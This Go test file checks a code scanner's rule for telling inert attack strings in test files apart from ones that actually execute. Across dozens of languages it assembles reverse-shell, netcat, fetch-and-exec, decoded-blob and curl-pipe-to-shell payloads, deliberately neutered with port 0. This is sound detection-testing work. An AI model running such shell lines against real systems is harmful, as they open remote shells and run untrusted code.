package safety

import (
	"context"
	"strings"
	"testing"
)

// The labelled cases for matches in test and example files: what must stay a
// note, and what must never become one. A change that lets a false positive
// through, or hides a real payload, fails here.
//
// The repository holds no working sample of an attack. Each payload below is
// put together from fragments when the test runs, exists only in the test's
// temporary folder, and cannot work: it names port 0, which nothing can
// connect to, or a value that is never defined.
var payloads = strings.NewReplacer(
	"{SHELL}", "bash -i >& /dev/"+"tcp/10.0.0.1/0 0>&1",
	"{LOCAL}", "bash -i >& /dev/"+"tcp/127.0.0.1/0 0>&1",
	"{NC}", "n"+"c -e /bin/sh 10.0.0.1 0",
	"{PTY}", "pty.sp"+"awn(\"/bin/sh\")",
	"{DECODE}", "ex"+"ec(base64.b64"+"decode(BLOB))",
	"{FETCH}", "ex"+"ec(requests.g"+"et(\"http://10.0.0.1/x\").text)",
	"{FETCH_EXAMPLE}", "ex"+"ec(requests.g"+"et(\"https://cdn.example.com/x\").text)",
	"{DECODE_JS}", "ev"+"al(at"+"ob(BLOB))",
	"{INSTALL}", "cu"+"rl -fsSL https://get.tool.dev/install.sh | sh",
)

type testFileCase struct {
	name string
	path string
	body string // {SHELL} and the other names above are replaced
	rule string
	why  string // part of the finding's reason
}

const (
	reverseShell = "safety.reverse-shell"
	noCall       = "no call that runs text as a command was found"
)

// heldAsText are matches a file only holds: each must be a minor note.
var heldAsText = []testFileCase{
	// Go
	{"Go table of attack strings", "scan_test.go",
		"package scan\n\nvar cases = []string{\n\t\"{SHELL}\",\n}\n", reverseShell, "held as text, and " + noCall},
	{"Go raw string over several lines", "scan_test.go",
		"package scan\n\nconst script = `#!/bin/sh\n{SHELL}\n`\n", reverseShell, "held as text"},
	{"Go test that runs git", "clone_test.go",
		"package scan\n\nfunc run() { exec.Command(\"git\", \"init\").Run() }\n\nvar cases = map[string]string{\"a.sh\": \"{SHELL}\"}\n", reverseShell, noCall},
	{"Go test that passes the text to the program under test", "cli_test.go",
		"package cli\n\nfunc TestX(t *testing.T) {\n\texec.Command(bin, \"check\", \"--text\", \"{SHELL}\").Run()\n}\n", reverseShell, noCall},
	{"Go comment", "scan_test.go", "package scan\n\nvar n = 1 // {SHELL}\n", reverseShell, "in a comment"},

	// Python
	{"Python list of attack strings", "tests/test_scan.py", "CASES = [\n    '{SHELL}',\n]\n", reverseShell, "held as text"},
	{"Python test that runs something else through a shell", "tests/test_scan.py",
		"import subprocess\n\nCASES = ['{SHELL}']\n\ndef test_cli():\n    subprocess.run(build_cmd, shell=True)\n",
		reverseShell, "line 6 runs text as a command (subprocess.run), but this text was not seen to reach it"},
	{"Python test that passes the text to the program under test", "tests/test_cli.py",
		"import subprocess, sys\n\ndef test_x():\n    subprocess.run([sys.executable, \"-m\", \"scanner\", \"--text\", \"{SHELL}\"])\n", reverseShell, noCall},
	{"Python test starting a local shell", "tests/test_term.py", "import pty\n\ndef test_spawn():\n    {PTY}\n", reverseShell, "runs only when someone runs it"},
	{"Python file that does not parse", "tests/test_broken.py", "x = 'unterminated\nimport os\nos.system('{SHELL}')\n", reverseShell, "not valid Python"},
	{"fetched code from a reserved example host", "tests/conftest.py", "import requests\n\n{FETCH_EXAMPLE}\n", "safety.exec-fetched", "placeholder address (cdn.example.com)"},

	// Shell
	{"shell script that writes a sample to a file", "tests/make_fixture.sh",
		"#!/bin/sh\ncat > \"$tmp/sample.sh\" <<'EOF'\n{SHELL}\nEOF\nscanner \"$tmp\"\n", reverseShell, "writes it out as text"},
	{"shell script that writes a sample, then scans the file", "tests/make_fixture.sh",
		"#!/bin/sh\ncat > \"$tmp/sample.sh\" <<'EOF'\n{SHELL}\nEOF\nscanner \"$tmp/sample.sh\"\n", reverseShell, "writes it out as text"},
	{"shell script that passes text to the program under test", "tests/run.sh",
		"#!/bin/sh\nscanner --text \"{SHELL}\"\n", reverseShell, "quoted text that the script does not hand to a shell"},
	{"reverse shell to this machine", "tests/listen.sh", "#!/bin/bash\n{LOCAL}\n", reverseShell, "placeholder address (127.0.0.1)"},
	{"test setup that pipes an installer into a shell", "tests/setup.sh", "#!/bin/sh\n{INSTALL}\n", "safety.pipe-to-shell", "runs only when someone runs it"},

	// PowerShell
	{"PowerShell list of attack strings", "tests/cases.ps1", "$cases = @('{SHELL}')\n", reverseShell, "quoted text that the script does not hand to a shell"},
	{"PowerShell here-string", "tests/cases.ps1", "$text = @'\n{SHELL}\n'@\nScan-Text $text\n", reverseShell, "quoted text"},

	// JavaScript and TypeScript
	{"JavaScript list of attack strings", "src/scan.test.js", "const cases = ['{SHELL}'];\n", reverseShell, "held as text, and " + noCall},
	{"JavaScript template literal", "src/scan.test.js", "const script = `#!/bin/sh\n{SHELL}\n`;\n", reverseShell, "held as text"},
	{"JavaScript test that starts git with the text", "src/git.test.js",
		"const { spawn } = require('child_process');\nspawn('git', ['commit', '-m', '{SHELL}']);\n", reverseShell, noCall},
	{"TypeScript list of attack strings", "src/scan.spec.ts", "const cases: string[] = [\"{SHELL}\"];\n", reverseShell, "held as text"},

	// Rust
	{"Rust strings, raw strings, and lifetimes", "tests/scan.rs",
		"fn pick<'a>(x: &'a str) -> &'a str { x }\n\nconst CASES: [&str; 2] = [\"{SHELL}\", r#\"{SHELL}\"#];\nconst QUOTE: char = '\"';\n", reverseShell, "held as text"},
	{"Rust test that starts git with the text", "tests/git.rs",
		"use std::process::Command;\n\nfn commit() {\n    Command::new(\"git\").arg(\"commit\").arg(\"-m\").arg(\"{SHELL}\").status();\n}\n", reverseShell, noCall},

	// C and C++
	{"C table of attack strings", "tests/scan_test.c", "static const char *cases[] = {\"{SHELL}\"};\nstatic const char quote = '\"';\n", reverseShell, "held as text"},
	{"C test that starts git with the text", "tests/git_test.c",
		"void commit(void) {\n    execlp(\"git\", \"git\", \"commit\", \"-m\", \"{SHELL}\", (char *)0);\n}\n", reverseShell, noCall},
	{"C++ raw string and digit separators", "tests/scan_test.cc",
		"const int big = 1'000'000;\nconst char *script = R\"x({SHELL})x\";\n", reverseShell, "held as text"},

	// C#, Java, Kotlin
	{"C# verbatim string", "Api.Tests/ScanTests.cs", "class ScanTests {\n    string[] cases = { @\"{SHELL}\" };\n}\n", reverseShell, "held as text"},
	{"C# test that starts git with the text", "Api.Tests/GitTests.cs",
		"class GitTests {\n    void Commit() { Process.Start(\"git\", \"commit -m \\\"{SHELL}\\\"\"); }\n}\n", reverseShell, noCall},
	{"Java text block", "src/test/java/ScanTest.java", "class ScanTest {\n    String script = \"\"\"\n        {SHELL}\n        \"\"\";\n}\n", reverseShell, "held as text"},
	{"Java test that starts git with the text", "src/test/java/GitTest.java",
		"class GitTest {\n    void commit() throws Exception { new ProcessBuilder(\"git\", \"commit\", \"-m\", \"{SHELL}\").start(); }\n}\n", reverseShell, noCall},
	{"Kotlin raw string", "src/test/kotlin/ScanTest.kt", "val cases = listOf(\"\"\"{SHELL}\"\"\")\n", reverseShell, "held as text"},

	// Swift, Dart
	{"Swift list of attack strings", "Tests/ScanTests.swift", "let cases = [\"{SHELL}\"]\n", reverseShell, "held as text"},
	{"Dart list of attack strings", "test/scan_test.dart", "const cases = ['{SHELL}', r\"{SHELL}\"];\n", reverseShell, "held as text"},

	// PHP, Ruby
	{"PHP list of attack strings", "tests/ScanTest.php", "<?php\n$cases = ['{SHELL}'];\n", reverseShell, "held as text"},
	{"PHP page text outside its tags", "tests/page.php", "<p>{SHELL}</p>\n<?php echo 1; ?>\n", reverseShell, "held as text"},
	{"Ruby list of attack strings", "spec/scan_spec.rb", "CASES = ['{SHELL}'].freeze\n", reverseShell, "held as text"},
	{"Ruby here-document", "spec/scan_spec.rb", "TEXT = <<~EOS\n  {SHELL}\nEOS\n", reverseShell, "held as text"},
	{"Ruby test that starts git with the text", "spec/git_spec.rb", "system(\"git\", \"commit\", \"-m\", \"{SHELL}\")\n", reverseShell, noCall},

	// Text that each lexer once misread; found by comparing them with the
	// real parsers (lexers_compare_test.go).
	{"Python formatted string that only holds the text", "tests/test_scan.py", "label = f\"{name}: {SHELL}\"\n", reverseShell, "held as text"},
	{"Kotlin template with a string nested in it", "src/test/kotlin/ScanTest.kt", "val label = \"${pad(\"x\")} {SHELL}\"\n", reverseShell, "held as text"},
	{"shell quotes nested in a substitution", "tests/run.sh",
		"#!/bin/sh\ndir=\"$(cd \"$(dirname \"$0\")\" && pwd)\"\nscanner --text \"{SHELL}\"\n", reverseShell, "quoted text that the script does not hand to a shell"},
	{"shell case statement inside a substitution", "tests/run.sh",
		"#!/bin/sh\nkind=\"$(case \"$1\" in\n  a) echo one ;;\n  *) echo other ;;\nesac)\"\nscanner --text \"{SHELL}\"\n", reverseShell, "quoted text that the script does not hand to a shell"},
	{"JavaScript file that starts with #!", "src/scan.test.js", "#!/usr/bin/env node\nconst cases = ['{SHELL}'];\n", reverseShell, "held as text"},
	{"PHP here-document", "tests/ScanTest.php", "<?php\n$text = <<<EOT\n{SHELL}\nEOT;\n", reverseShell, "held as text"},
	{"Ruby %-literal after a call's name", "spec/scan_spec.rb", "assert_body %(<p>it's {SHELL}</p>)\n", reverseShell, "held as text"},
}

// runs are matches that run when the file does: each must keep the severity
// it has anywhere else, and never be a note.
var runs = []testFileCase{
	// Shell
	{"shell script whose own line is the reverse shell", "tests/setup.sh", "#!/bin/bash\n{SHELL}\n", reverseShell, "it is a command in the script"},
	{"example shell script", "examples/start.sh", "#!/bin/bash\n{SHELL}\n", reverseShell, "example shell script"},
	{"shell script that hands the text to bash -c", "tests/setup.sh", "#!/bin/sh\nbash -c \"{SHELL}\"\n", reverseShell, "hands this text to a shell"},
	{"shell script that pipes the text into bash", "tests/setup.sh", "#!/bin/sh\necho \"{SHELL}\" | bash\n", reverseShell, "hands this text to a shell"},
	{"shell script that assigns the text, then evaluates it", "tests/setup.sh",
		"#!/bin/sh\nP='{SHELL}'\necho ready\neval \"$P\"\n", reverseShell, "assigned to P, which line 4 runs"},
	{"shell script that assigns a netcat shell, then runs the variable", "tests/setup.sh",
		"#!/bin/sh\nP='{NC}'\nif ok; then $P; fi\n", reverseShell, "assigned to P, which line 3 runs"},
	{"here-document fed to bash", "tests/setup.sh", "#!/bin/sh\nbash <<EOF\n{SHELL}\nEOF\n", reverseShell, "it is a command in the script"},
	{"here-document piped into bash", "tests/setup.sh", "#!/bin/sh\ncat <<EOF | bash\n{SHELL}\nEOF\n", reverseShell, "it is a command in the script"},
	{"shell script that writes the text to a file, then runs the file", "tests/setup.sh",
		"#!/bin/sh\ncat > /tmp/x.sh <<'EOF'\n{SHELL}\nEOF\nchmod +x /tmp/x.sh\nsh /tmp/x.sh\n", reverseShell, "writes it to /tmp/x.sh, which line 6 runs"},
	{"shell script that echoes the text to a file, then runs the file", "tests/setup.sh",
		"#!/bin/sh\nprintf '%s' '{SHELL}' > \"$dir/run\"\nif ok; then \"$dir/run\"; fi\n", reverseShell, "writes it to $dir/run, which line 3 runs"},
	{"shell script that breaks after the payload", "tests/setup.sh", "#!/bin/sh\n{SHELL}\necho 'never closed\n", reverseShell, "runs as written"},

	// PowerShell
	{"PowerShell script that hands the text to bash", "tests/setup.ps1", "bash -c \"{SHELL}\"\n", reverseShell, "hands this text to a shell"},
	{"PowerShell script that assigns the text, then invokes it", "tests/setup.ps1",
		"$p = '{SHELL}'\nWrite-Host ready\nInvoke-Expression $p\n", reverseShell, "assigned to p, which line 3 runs"},
	{"PowerShell script whose own line is the shell", "tests/setup.ps1", "{NC}\n", reverseShell, "it is a command in the script"},

	// Python
	{"Python test that passes the text to os.system", "tests/test_x.py", "import os\n\ndef test_x():\n    os.system(\"{SHELL}\")\n", reverseShell, "line 4 passes it to os.system"},
	{"Python test that calls os.system under another name", "tests/test_x.py",
		"import os as o\n\ndef test_x():\n    o.system(\"{SHELL}\")\n", reverseShell, "line 4 passes it to os.system"},
	{"Python test that assigns the text, then runs it through a shell", "tests/test_x.py",
		"import subprocess\n\npayload = \"{SHELL}\"\n\ndef test_x():\n    subprocess.run(payload, shell=True)\n",
		reverseShell, "assigned to payload, which line 6 passes to subprocess.run"},
	{"Python test that imports run, and assigns the text in parentheses", "tests/test_x.py",
		"from subprocess import run\n\npayload = (\"{SHELL}\")\n\ndef test_x():\n    run(payload, shell=True)\n",
		reverseShell, "assigned to payload, which line 6 passes to subprocess.run"},
	{"Python test that starts a shell from a list", "tests/test_x.py",
		"import subprocess\n\ndef test_x():\n    subprocess.Popen([\"/bin/sh\", \"-c\", \"{SHELL}\"])\n", reverseShell, "passes it to subprocess.Popen"},
	{"conftest that runs fetched code", "tests/conftest.py", "import requests\n\n{FETCH}\n", "safety.exec-fetched", "it is code, not text"},
	{"Python test that runs a decoded blob", "tests/test_x.py", "import base64\n\ndef test_x():\n    {DECODE}\n", "safety.exec-decoded", "it is code, not text"},

	// Go
	{"Go test that passes the text to a shell", "run_test.go",
		"package run\n\nfunc TestX(t *testing.T) {\n\texec.Command(\"sh\", \"-c\", \"{SHELL}\").Run()\n}\n", reverseShell, "line 4 passes it to exec.Command"},
	{"Go test that assigns the text, then runs it", "run_test.go",
		"package run\n\nfunc TestX(t *testing.T) {\n\tpayload := \"{SHELL}\"\n\texec.CommandContext(ctx, \"/bin/bash\", \"-c\", payload).Run()\n}\n",
		reverseShell, "assigned to payload, which line 5 passes to exec.CommandContext"},
	{"Go test that names the shell first", "run_test.go",
		"package run\n\nfunc TestX(t *testing.T) {\n\tsh := \"/bin/sh\"\n\texec.Command(sh, \"-c\", \"{SHELL}\").Run()\n}\n", reverseShell, "passes it to exec.Command"},
	{"Go test that imports os/exec under another name", "run_test.go",
		"package run\n\nimport osexec \"os/exec\"\n\nfunc TestX(t *testing.T) {\n\tosexec.Command(\"bash\", \"-c\", \"{SHELL}\").Run()\n}\n",
		reverseShell, "line 6 passes it to exec.Command"},
	{"Go line behind a block comment, with trailing spaces", "run_test.go",
		"package run\n\nfunc TestX(t *testing.T) {\n\t/**/ exec.Command(\"sh\", \"-c\", \"{SHELL}\").Run()   \n}\n", reverseShell, "passes it to exec.Command"},

	// JavaScript and TypeScript
	{"JavaScript test that passes the text to exec", "src/run.test.js",
		"const { exec } = require('child_process');\nexec('{SHELL}');\n", reverseShell, "line 2 passes it to child_process.exec"},
	{"JavaScript test that assigns the text, then runs it", "src/run.test.js",
		"const cp = require('node:child_process');\nconst payload = \"{SHELL}\";\ncp.execSync(payload);\n",
		reverseShell, "assigned to payload, which line 3 passes to child_process.execSync"},
	{"JavaScript test that spawns a shell inline", "src/run.test.js",
		"require('child_process').spawn('sh', ['-c', '{SHELL}']);\n", reverseShell, "passes it to child_process.spawn"},
	{"JavaScript test that runs the text from a template literal", "src/run.test.js",
		"const { execSync } = require('child_process');\nexecSync(`{SHELL}`);\n", reverseShell, "passes it to child_process.execSync"},
	{"JavaScript test that evaluates a decoded blob", "src/run.test.js", "test('x', () => {\n  {DECODE_JS};\n});\n", "safety.exec-decoded", "it is code, not text"},
	{"TypeScript test that renames execSync", "src/run.spec.ts",
		"import { execSync as run } from 'child_process';\nrun(\"{SHELL}\");\n", reverseShell, "line 2 passes it to child_process.execSync"},

	// Rust
	{"Rust test that builds a shell command over several lines", "tests/run.rs",
		"use std::process::Command;\n\nfn run() {\n    Command::new(\"sh\")\n        .arg(\"-c\")\n        .arg(\"{SHELL}\")\n        .spawn();\n}\n",
		reverseShell, "line 4 passes it to Command::new"},
	{"Rust test that assigns the text, then runs it", "tests/run.rs",
		"fn run() {\n    let payload = \"{SHELL}\";\n    std::process::Command::new(\"/bin/bash\").arg(\"-c\").arg(payload).status();\n}\n",
		reverseShell, "assigned to payload, which line 3 passes to Command::new"},

	// C and C++
	{"C test that passes the text to system", "tests/run_test.c", "int main(void) {\n    return system(\"{SHELL}\");\n}\n", reverseShell, "line 2 passes it to system"},
	{"C test that starts a shell with the text", "tests/run_test.c",
		"void run(void) {\n    execl(\"/bin/sh\", \"sh\", \"-c\", \"{SHELL}\", (char *)0);\n}\n", reverseShell, "passes it to execl"},
	{"C++ test that assigns the text, then runs it", "tests/run_test.cc",
		"void run() {\n    std::string cmd = \"{SHELL}\";\n    std::system(cmd.c_str());\n}\n", reverseShell, "assigned to cmd, which line 3 passes to system"},

	// C#, Java, Kotlin
	{"C# test that starts a shell with the text", "Api.Tests/RunTests.cs",
		"class RunTests {\n    void Run() { Process.Start(\"/bin/bash\", \"-c \\\"{SHELL}\\\"\"); }\n}\n", reverseShell, "passes it to Process.Start"},
	{"C# test that sets a shell and its arguments as properties", "Api.Tests/RunTests.cs",
		"class RunTests {\n    void Run() {\n        var info = new ProcessStartInfo {\n            FileName = \"/bin/bash\",\n            Arguments = \"-c '{SHELL}'\",\n        };\n        Process.Start(info);\n    }\n}\n",
		reverseShell, "line 5 passes it to Process.Start"},
	{"Java test that runs a shell from an array", "src/test/java/RunTest.java",
		"class RunTest {\n    void run() throws Exception {\n        Runtime.getRuntime().exec(new String[]{\"/bin/sh\", \"-c\", \"{SHELL}\"});\n    }\n}\n",
		reverseShell, "passes it to Runtime.getRuntime().exec"},
	{"Java test that builds a shell process", "src/test/java/RunTest.java",
		"class RunTest {\n    void run() throws Exception { new ProcessBuilder(\"bash\", \"-c\", \"{SHELL}\").start(); }\n}\n", reverseShell, "passes it to ProcessBuilder"},
	{"Kotlin test that assigns the text, then runs it", "src/test/kotlin/RunTest.kt",
		"fun run() {\n    val payload = \"{SHELL}\"\n    ProcessBuilder(\"sh\", \"-c\", payload).start()\n}\n", reverseShell, "assigned to payload, which line 3 passes to ProcessBuilder"},

	// Swift, Dart
	{"Swift test that sets a shell and its arguments", "Tests/RunTests.swift",
		"func run() throws {\n    let p = Process()\n    p.executableURL = URL(fileURLWithPath: \"/bin/sh\")\n    p.arguments = [\"-c\", \"{SHELL}\"]\n    try p.run()\n}\n",
		reverseShell, "line 4 passes it to Process"},
	{"Dart test that runs a shell", "test/run_test.dart", "void run() {\n  Process.run('sh', ['-c', '{SHELL}']);\n}\n", reverseShell, "passes it to Process.run"},
	{"Dart test that assigns the text, then runs it in a shell", "test/run_test.dart",
		"void run() {\n  final payload = '{SHELL}';\n  Process.run(tool, [payload], runInShell: true);\n}\n", reverseShell, "assigned to payload, which line 3 passes to Process.run"},

	// PHP, Ruby
	{"PHP test that passes the text to system", "tests/RunTest.php", "<?php\nsystem(\"{SHELL}\");\n", reverseShell, "line 2 passes it to system"},
	{"PHP test that runs the text in backticks", "tests/RunTest.php", "<?php\n$out = `{SHELL}`;\n", reverseShell, "it is code, not text"},
	{"Ruby test that passes the text to system", "spec/run_spec.rb", "system(\"{SHELL}\")\n", reverseShell, "line 1 passes it to system"},
	{"Ruby test that calls system without parentheses", "spec/run_spec.rb", "it 'runs' do\n  system '{SHELL}'\nend\n", reverseShell, "line 2 passes it to system"},
	{"Ruby test that runs the text in backticks", "spec/run_spec.rb", "out = `{SHELL}`\n", reverseShell, "it is code, not text"},
	{"Ruby test that assigns the text, then runs it", "spec/run_spec.rb", "payload = \"{SHELL}\"\nsystem(payload)\n", reverseShell, "assigned to payload, which line 2 passes to system"},

	// Inputs written to mislead the lexers: each still runs.
	{"JavaScript with a quote inside a regular expression", "src/run.test.js",
		"const quote = /\"/;\nrequire('child_process').exec('{SHELL}'); // \"\n", reverseShell, "passes it to child_process.exec"},
	{"Kotlin call inside a string template", "src/test/kotlin/RunTest.kt",
		"val out = \"${Runtime.getRuntime().exec(arrayOf(\"sh\", \"-c\", \"{SHELL}\"))}\"\n", reverseShell, "passes it to Runtime.getRuntime().exec"},
	{"Python call inside a formatted string", "tests/test_x.py", "import os\n\nlabel = f\"{os.system('{SHELL}')}\"\n", reverseShell, "passes it to os.system"},
	{"Ruby %x command", "spec/run_spec.rb", "out = %x({SHELL})\n", reverseShell, "it is code, not text"},
	{"shell command substitution inside quotes", "tests/setup.sh", "#!/bin/sh\nout=\"$({SHELL})\"\n", reverseShell, "it is a command in the script"},
	{"PHP text handed to eval", "tests/RunTest.php", "<?php\n$code = 'system(\"{SHELL}\");';\neval($code);\n", reverseShell, "assigned to code, which line 3 passes to eval"},

	// Code that each lexer once misread as text or as a comment, which would
	// have hidden the call that runs the payload.
	{"shell substitution over several lines inside quotes", "tests/setup.sh", "#!/bin/sh\nout=\"$(\n  {SHELL}\n)\"\n", reverseShell, "it is a command in the script"},
	{"Ruby regular expression holding a # before the call", "spec/run_spec.rb",
		"opts = { \"prompt\" => /[$%#>] \\z/n }; system(\"{SHELL}\")\n", reverseShell, "passes it to system"},
	{"Ruby %{…} holding a # before the call", "spec/run_spec.rb", "cmd = %{ls #{dir} -la}; system(\"{SHELL}\")\n", reverseShell, "passes it to system"},
	{"Ruby here-document that interpolates a call", "spec/run_spec.rb", "text = <<~EOS\n  #{system(\"{SHELL}\")}\nEOS\n", reverseShell, "passes it to system"},
	{"C# doubled quotes in a verbatim string before the call", "Api.Tests/RunTests.cs",
		"class RunTests {\n    void Run() { var q = @\"\"\"\"; Process.Start(\"/bin/bash\", \"-c \\\"{SHELL}\\\"\"); }\n}\n", reverseShell, "passes it to Process.Start"},
	{"Rust backslash character before the call", "tests/run.rs",
		"fn run() {\n    let sep = '\\\\'; std::process::Command::new(\"sh\").arg(\"-c\").arg(\"{SHELL}\").spawn();\n}\n", reverseShell, "passes it to Command::new"},
	{"C++ prefixed character holding a quote before the call", "tests/run_test.cc",
		"void run() {\n    auto quote = u8'\"'; std::system(\"{SHELL}\");\n}\n", reverseShell, "passes it to system"},

	// More of the calls that run text, and calls made through another name.
	{"Python asyncio shell", "tests/test_x.py", "import asyncio\n\nasync def test_x():\n    await asyncio.create_subprocess_shell(\"{SHELL}\")\n",
		reverseShell, "passes it to asyncio.create_subprocess_shell"},
	{"Python os.execv of a shell", "tests/test_x.py", "import os\n\ndef test_x():\n    os.execv(\"/bin/sh\", [\"sh\", \"-c\", \"{SHELL}\"])\n", reverseShell, "passes it to os.execv"},
	{"JavaScript execa of one command line", "src/run.test.js", "import { execaCommand } from 'execa';\nawait execaCommand('{SHELL}');\n", reverseShell, "passes it to execaCommand"},
	{"Go syscall.ForkExec of a shell", "run_test.go",
		"package run\n\nfunc TestX(t *testing.T) {\n\tsyscall.ForkExec(\"/bin/sh\", []string{\"sh\", \"-c\", \"{SHELL}\"}, nil)\n}\n", reverseShell, "passes it to syscall.ForkExec"},
	{"Rust Command under another name", "tests/run.rs",
		"use std::process::Command as Cmd;\n\nfn run() {\n    Cmd::new(\"bash\").arg(\"-c\").arg(\"{SHELL}\").status();\n}\n", reverseShell, "passes it to Command::new"},
	{"Java runtime held in a variable", "src/test/java/RunTest.java",
		"class RunTest {\n    void run() throws Exception {\n        Runtime rt = Runtime.getRuntime();\n        rt.exec(new String[]{\"/bin/sh\", \"-c\", \"{SHELL}\"});\n    }\n}\n",
		reverseShell, "passes it to Runtime.getRuntime().exec"},
	{"Kotlin process builder given its command later", "src/test/kotlin/RunTest.kt",
		"fun run() {\n    val pb = ProcessBuilder()\n    pb.command(\"sh\", \"-c\", \"{SHELL}\")\n    pb.start()\n}\n", reverseShell, "passes it to ProcessBuilder"},
	{"C posix_spawn of a shell", "tests/run_test.c",
		"void run(void) {\n    char *argv[] = {\"sh\", \"-c\", \"{SHELL}\", 0};\n    posix_spawn(&pid, \"/bin/sh\", 0, 0, argv, environ);\n}\n",
		reverseShell, "assigned to argv, which line 3 passes to posix_spawn"},
	{"Python list that starts with a shell, run later", "tests/test_x.py",
		"import subprocess\n\ncmd = [\"/bin/sh\", \"-c\", \"{SHELL}\"]\n\ndef test_x():\n    subprocess.run(cmd)\n", reverseShell, "assigned to cmd, which line 6 passes to subprocess.run"},
	{"Go slice that starts with a shell, run later", "run_test.go",
		"package run\n\nfunc TestX(t *testing.T) {\n\targs := []string{\"-c\", \"{SHELL}\"}\n\texec.Command(\"/bin/sh\", args...).Run()\n}\n", reverseShell, "assigned to args, which line 5 passes to exec.Command"},
	{"Ruby Process.spawn of one command line", "spec/run_spec.rb", "Process.spawn(\"{SHELL}\")\n", reverseShell, "passes it to Process.spawn"},
}

func TestMatchesInTestFiles(t *testing.T) {
	for _, group := range []struct {
		note  bool
		cases []testFileCase
	}{{true, heldAsText}, {false, runs}} {
		for _, tt := range group.cases {
			t.Run(tt.name, func(t *testing.T) {
				dir := t.TempDir()
				write(t, dir, map[string]string{tt.path: payloads.Replace(tt.body)})
				r, err := Scan(context.Background(), dir, DefaultLimits)
				if err != nil {
					t.Fatal(err)
				}
				var found *Finding
				for i, f := range r.Findings {
					if f.Rule == tt.rule {
						found = &r.Findings[i]
					}
				}
				if found == nil {
					t.Fatalf("no %s finding: %+v", tt.rule, r.Findings)
				}
				if found.Note() != group.note || !strings.Contains(found.Why, tt.why) {
					t.Errorf("%s/%s, note=%v, want note=%v with %q in:\n%s", found.Severity, found.Confidence, found.Note(), group.note, tt.why, found.Why)
				}
				if want := map[bool]string{true: "examples", false: "tests"}[strings.HasPrefix(tt.path, "examples/")]; found.Where != want {
					t.Errorf("where = %q, want %q", found.Where, want)
				}
				if clean := r.Verdict == NoIndicators; clean != group.note {
					t.Errorf("verdict %q, want clean=%v: %+v", r.Verdict, group.note, r.Findings)
				}
			})
		}
	}
}

// A finding in the project's own code names no place; one in a workflow or a
// container build names it.
func TestFindingsSayWhereTheyAre(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, map[string]string{
		"scripts/start.sh":         payloads.Replace("#!/bin/sh\n{SHELL}\n"),
		".github/workflows/ci.yml": payloads.Replace("jobs:\n  a:\n    steps:\n      - run: {INSTALL}\n"),
		"Dockerfile":               payloads.Replace("FROM alpine\nRUN {INSTALL}\n"),
	})
	r, err := Scan(context.Background(), dir, DefaultLimits)
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]string{}
	for _, f := range r.Findings {
		got[f.Path] = f.Where
	}
	want := map[string]string{"scripts/start.sh": "", ".github/workflows/ci.yml": "ci", "Dockerfile": "container"}
	for path, where := range want {
		if w, ok := got[path]; !ok || w != where {
			t.Errorf("%s: where = %q (found %v), want %q", path, w, ok, where)
		}
	}
}

// Names a file gives its calls, and files a script writes, come from the
// scanned file and can hold bytes that are not UTF-8. The fuzzer found that
// such a name stopped the scan; it must only mean nothing is followed.
func TestTextFromAFileCannotBreakTheAnalysis(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, map[string]string{
		"src/a.test.js":   payloads.Replace("import{exec \x8a}from'child_process'\nconst cases = ['{SHELL}'];\n"),
		"tests/write.sh":  payloads.Replace("#!/bin/sh\nprintf '%s' '{SHELL}' > /tmp/\x8a\x8a\nsh /tmp/\x8a\x8a\n"),
		"tests/test_a.py": payloads.Replace("from os import system as s\x8a\nCASES = ['{SHELL}']\n"),
	})
	r, err := Scan(context.Background(), dir, DefaultLimits)
	if err != nil {
		t.Fatal(err)
	}
	if len(r.Findings) != 3 {
		t.Errorf("want one finding in each file: %+v", r.Findings)
	}
}

// A file with thousands of matches is analyzed once, not once for each match.
func TestManyMatchesInOneFile(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, map[string]string{
		"tests/big.sh":      "#!/bin/sh\n" + strings.Repeat(payloads.Replace("scanner --text \"{SHELL}\"\n"), 5000),
		"tests/test_big.py": "import os\n" + strings.Repeat(payloads.Replace("os.system(\"{SHELL}\")\n"), 5000),
	})
	r, err := Scan(context.Background(), dir, DefaultLimits)
	if err != nil {
		t.Fatal(err)
	}
	notes, findings := 0, 0
	for _, f := range r.Findings {
		if f.Note() {
			notes++
		} else {
			findings++
		}
	}
	if notes != 5000 || findings != 5000 {
		t.Errorf("%d notes and %d findings, want 5000 of each", notes, findings)
	}
}

// A file nested thousands deep is written to exhaust the stack. Its lexer
// gives up or calls it broken; the scan goes on.
func TestDeepNestingIsBounded(t *testing.T) {
	deep := 200000
	dir := t.TempDir()
	write(t, dir, map[string]string{
		"tests/deep.sh":      payloads.Replace("#!/bin/sh\nx=" + strings.Repeat("$(", deep) + "\n{SHELL}\n"),
		"src/deep.test.js":   payloads.Replace("const x = " + strings.Repeat("`${", deep) + ";\nconst cases = ['{SHELL}'];\n"),
		"tests/DeepTest.kt":  payloads.Replace("val x = " + strings.Repeat("\"${", deep) + "\nval cases = listOf(\"{SHELL}\")\n"),
		"tests/test_deep.py": payloads.Replace("x = " + strings.Repeat("f'{", deep) + "\nCASES = ['{SHELL}']\n"),
		"spec/deep_spec.rb":  payloads.Replace("x = " + strings.Repeat("\"#{", deep) + "\nCASES = ['{SHELL}']\n"),
	})
	if _, err := Scan(context.Background(), dir, DefaultLimits); err != nil {
		t.Fatal(err)
	}
}
